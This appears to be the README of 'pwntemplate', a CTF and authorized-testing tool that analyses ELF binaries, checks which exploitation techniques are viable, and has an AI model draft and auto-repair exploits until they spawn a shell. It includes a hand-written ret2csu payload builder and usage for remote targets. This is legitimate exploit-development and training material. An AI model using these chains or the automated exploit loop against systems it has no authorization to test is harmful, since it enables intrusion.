<div align="center">

<img src="assets/logo.svg" alt="pwntemplate" width="420"/>

### pwn analysis · verified techniques · AI-built exploits

[![Python](https://img.shields.io/badge/python-3.8%2B-blue.svg)](https://www.python.org/)
[![pwntools](https://img.shields.io/badge/built%20on-pwntools-orange.svg)](https://github.com/Gallopsled/pwntools)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)
[![PRs welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](#contributing)

*Point it at a binary. It recaps the protections, proves which exploitation
techniques are actually viable, mines the exact gadgets you need, and — if you
ask — writes and **self-repairs** a working exploit.*

</div>

---

## Scope & intended use

`pwntemplate` is a binary exploitation research tool. It's built for:

- **CTF challenges** — local or remote, practice or competition
- **Authorized penetration testing** — systems you have explicit written
  permission to test
- **Your own binaries** — vulnerability research, coursework, exploit-dev
  practice on software you own or control

It is **not** intended for use against systems, networks, or binaries you do
not own or lack explicit authorization to test. The AI-assisted drafting and
`--repair` features generate and execute payloads automatically — treat that
capability with the same care you'd apply to running any exploit by hand, and
only point it at targets you're authorized to attack.

If you're not sure whether a target is in scope, it isn't — get permission
first.

---

## The difference in one screen

Most tools tell you *"ret2csu looks possible."* `pwntemplate` recovers the
`__libc_csu_init` register layout during analysis and hands you a one-liner that
already knows **which** function to leak with and builds the frame for you.

<table>
<tr><th>Traditional Ret2CSU (by hand)</th><th>With pwntemplate</th></tr>
<tr valign="top"><td>

```python
# find the two gadgets yourself
csu_pop  = 0x40119a   # pop rbx;rbp;r12;r13;r14;r15;ret
csu_call = 0x401180   # mov rdx,r15; mov rsi,r14;
                      # mov edi,r13d; call [r12+rbx*8]

def csu(fnptr, edi, rsi, rdx, ret):
    p  = p64(csu_pop)
    p += p64(0)        # rbx=0  -> [r12+rbx*8]
    p += p64(1)        # rbp=1  -> loop exits
    p += p64(fnptr)    # r12 = ptr to call
    p += p64(edi)      # r13 -> edi
    p += p64(rsi)      # r14 -> rsi
    p += p64(rdx)      # r15 -> rdx
    p += p64(csu_call)
    p += b'A'*0x38     # <- get THIS exactly right
    p += p64(ret)
    return p

# you also pick the leak fn + its GOT slot,
# know the calling convention, thread main back
pl  = b'A'*OFFSET
pl += csu(elf.got['write'], 1,
          elf.got['write'], 8, elf.sym['main'])
```

</td><td>

```python
# the CSU layout was auto-recovered during
# analysis; you say only "leak, then return
# to main" — it picks the fn and builds it

payload, fn, got = Ret2Csu_leak(
                       main_addr=elf.sym['main'])

io.sendline(b'A'*OFFSET + payload)
leak = u64(io.recv(6).ljust(8, b'\x00'))
libc.address = leak - libc.sym[fn]
#            fn == whichever GOT fn it used
```

<br>

*Need an explicit call instead of a leak?*

```python
Ret2Csu(elf.plt['func'], rdi=a, rsi=b, rdx=c)
```

The `0x38` padding, the `rbx=0`/`rbp=1` loop
condition, and the register→arg mapping (even
when the compiler reorders the pops) are all
handled from the recovered `CSU_LAYOUT`.

</td></tr></table>

> More before/after comparisons — **ret2dlresolve, one_gadget, libc-id, NX bypass, format string** — in **[docs/COMPARISON.md](docs/COMPARISON.md)**.

## Demos

<details open>
<summary><b>▶ <code>pwntemplate ./demo</code> — banner + verified technique checklist</b></summary>

```text
┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃                       __                       __      __                            ┃
┃   ______      ______ / /____  ____ ___  ____  / /___ _/ /____                        ┃
┃  / __ \ | /| / / __ \/ __/ _ \/ __ `__ \/ __ \/ / __ `/ __/ _ \                      ┃
┃ / /_/ / |/ |/ / / / / /_/  __/ / / / / / /_/ / / /_/ / /_/  __/                      ┃
┃ / .___/|__/|__/_/ /_/\__/\___/_/ /_/ /_/ .___/_/\__,_/\__/\___/                      ┃
┃/_/                                    /_/                                            ┃
┃  v1.0.0   pwn analysis  •  verified techniques  •  AI-built exploits                 ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

           Exploitation Technique Checklist (verified)
  Technique          Status    Why / what's missing
  ───────────────────────────────────────────────────────────────────────
  ret2libc           ✔ YES     needs libc leak via puts() then system from libc
  ret2plt leak       ✔ YES     leak puts(got) → libc base
  ret2csu            ✘ NO      __libc_csu_init popper/caller not both found
  SROP               ✘ NO      no syscall/int 0x80 gadget; no pop rax/eax
  one_gadget         ✔ YES     4 candidate(s): 0xe1e6f, 0xff54a, … + constraints
  Shellcode (NX off) ✘ NO      NX enabled — stack/heap not executable
  mprotect RWX       ✘ NO      no mprotect+read and no syscall+POP_RAX path
  ORW chain          ✘ NO      no syscall gadget; no open+read+write via PLT
  GOT overwrite      ✘ NO      no write-what-where gadget and no format string
  ret2dlresolve      ✔ YES     forge reloc → _dl_runtime_resolve(system) @ 0x404e00
  Format String      ✘ NO      no printf(non-literal) call site found
```

Full transcript: [`docs/demos/analyze.txt`](docs/demos/analyze.txt).
</details>

<details open>
<summary><b>▶ POC — ret2csu solved two ways: <code>solve_pwntemplate.py</code> (generated) vs <code>manual.py</code> (hand-written), both pop a shell</b></summary>

<br>
<img src="examples/ret2csu/compare.gif" alt="pwntemplate" width="1200px"/>

</details>

## Features

- **Per-challenge workdir** — binary + libc copied in; every artifact cached
  (`analysis.json`, disasm, decompile, gadgets, one_gadget, seccomp).
- **Rigorous technique verification** — 11 techniques marked viable *only* when
  every prerequisite truly exists, each with a reason. No RELRO/`printf("%s")`
  false positives.
- **Smart gadget hunting** — multi-pop chains, write-what-where arithmetic
  gadgets, and auto-recovered `__libc_csu_init` layout for ret2csu.
- **one_gadget with constraints** — the exact `[r15]==NULL …` conditions, not
  just a count, so you pick a satisfiable one.
- **Format-string auto-fuzzer** — finds the `%N$p` input offset and classifies
  every leak (canary/libc/PIE/stack/heap). Standalone tool with its own
  [full manual](docs/FUZZER.md).
- **libc brute helper** — `find_libc_rip()` returns *all* candidate libcs with
  resolved `system`/`binsh` so you can identify the remote.
- **AI assistant + self-repair** — feeds cached analysis to Claude, writes
  `xploit_ai.py`, then runs & fixes it until it gets a shell. Official API or a
  custom relay.

## Supported architectures

`pwntemplate` targets **x86 Linux ELF** binaries:

| architecture | support |
|--------------|---------|
| **x86-64 (amd64)** | ✅ full — every technique, incl. ret2csu, SROP, gadget mining |
| **x86 (i386, 32-bit)** | ✅ supported — fuzzer, SROP/`int 0x80`, ret2libc/plt/dlresolve, leak parsing (ret2csu is x86-64-only by nature) |
| **ARM / AArch64 / MIPS / RISC-V** | ❌ not supported — gadgets, register conventions, and templates assume x86 |

Non-x86 binaries aren't rejected outright, but the recovered gadgets and
generated template won't be meaningful — treat amd64 as the primary target and
i386 as well-supported.

## Install

```bash
git clone https://github.com/DarkAngel-0x0/pwntemplate
cd pwntemplate

make install          # pip-installs the package AND the external tools below
# └── equivalent to:  pip install -e .  &&  ./scripts/install-deps.sh
```

`pip install -e .` alone gives you the `pwntemplate` command and the Python deps
(`pwntools`, `rich`, `requests`, `ROPgadget`). The **external CLI tools** —
`radare2`, `one_gadget`, `seccomp-tools`, `checksec`, `objdump`, `gdb` — are
installed by [`scripts/install-deps.sh`](scripts/install-deps.sh) (apt + gem),
which is **idempotent** and skips anything already present. Run it standalone any
time with `make deps`. Missing tools only degrade the related feature; the core
still works.

```bash
pip install -e ".[ai]"        # optional: the anthropic SDK (raw-HTTP path needs no SDK)
```

## Quick start

```bash
pwntemplate ./chall                        # analyze + generate xploit.py
pwntemplate ./chall --host 1.2.3.4 --port 1337
pwntemplate ./chall --ai --api-key sk-...  # let Claude draft xploit_ai.py
pwntemplate ./chall --repair               # draft + auto-fix until it pops a shell
```

Try it now on the bundled example:

```bash
cd examples && make && pwntemplate ./demo
```

Everything lands in `pwn_challenge_<name>/`. Full guide:
**[docs/MANUAL.md](docs/MANUAL.md)**.

### Local vs. remote — what `--host/--port` actually do

They are **two different times**, and they don't conflict:

- **`--host/--port` at *generation* time** only **bake a default target into the
  script**, so `args.HOST or "1.2.3.4"`. It runs *nothing* — it just means you
  won't have to retype the address later.
- **`REMOTE [host] [port]` at *run* time** is what actually connects. With no
  args the exploit runs **locally**; add `REMOTE` to hit the baked-in default,
  or pass host/port to override it on the spot.

```bash
pwntemplate ./chall --host 1.2.3.4 --port 1337   # bakes default into xploit.py
python3 xploit.py                                 # LOCAL process
python3 xploit.py REMOTE                           # -> 1.2.3.4:1337 (the baked default)
python3 xploit.py REMOTE other.host 31337          # -> override for this run
```

If you never pass `--host/--port`, the default is just `127.0.0.1:1337`, and you
always override at run time with `REMOTE host port`.

### AI backend — not locked to Anthropic

The assistant speaks the **Anthropic Messages API** (`/v1/messages`). That means:

- **Default:** the official Anthropic API — `--api-key` (or `ANTHROPIC_API_KEY`).
- **Any other model:** point `--base-url` (or `ANTHROPIC_BASE_URL`) at a gateway
  that exposes an Anthropic-compatible endpoint. A gateway like
  [**LiteLLM**](https://github.com/BerriAI/litellm) proxies **OpenAI, Gemini,
  local Ollama, Groq, …** behind `/v1/messages`, so you can drive `pwntemplate`
  with whatever model you want — just set `--model` to that gateway's model id.
- **Relays that gate on the official client** are auto-handled: if a `--base-url`
  is set and the `claude` CLI is installed, calls route through it.

```bash
# official Anthropic
pwntemplate ./chall --ai --api-key sk-ant-...

# any model via a LiteLLM (or similar) gateway
pwntemplate ./chall --ai \
    --base-url http://localhost:4000 \
    --api-key  sk-litellm-... \
    --model    gpt-4o           # or gemini-1.5-pro, ollama/llama3, ...
```

Backends are tried in order: **claude CLI** (when a relay is set) → **anthropic
SDK** → **raw HTTP** (needs only `requests`).

### A note on `--repair` reliability

`--repair` drafts an exploit, runs it, and iterates based on the failure —
but it is **not guaranteed to succeed**, and results vary significantly by
model:

- **Model capability matters a lot.** `--repair` leans on the model's ability
  to read disassembly, reason about offsets/gadgets, and debug its own
  mistakes across iterations. Frontier models (Claude, GPT-4-class, etc.)
  handle this reasonably well. Smaller or older models — a quantized local
  Ollama model, an older open-weights checkpoint, etc. — may loop without
  converging, misread the cached analysis, or produce a plausible-looking
  but wrong payload.
- **It can fail silently in subtle ways.** A weaker model may "fix" an
  exploit by changing something unrelated to the actual bug, produce a
  script that runs without errors but doesn't pop a shell, or give up after
  the retry budget without saying why clearly.
- **Always review the generated script.** Treat `xploit_ai.py` (and any
  `--repair` output) as a **draft**, not a finished exploit. Read it before
  trusting it, especially against a remote target.
- **The verified technique checklist is independent of this.** The
  checklist from `pwntemplate ./chall` is deterministic and doesn't depend
  on any AI model — only the `--ai`/`--repair` *drafting* step does.

If a repair loop isn't converging, switching to a stronger model (or the
official Anthropic API) usually resolves it faster than tuning retry counts.

## Contributing

Issues and PRs welcome. Run the example and the standalone fuzzer
(`python3 -m pwntemplate.fuzzer ./demo`) as smoke tests before submitting.

## License

MIT © DarkAngel-0x0. Built on [pwntools](https://github.com/Gallopsled/pwntools).
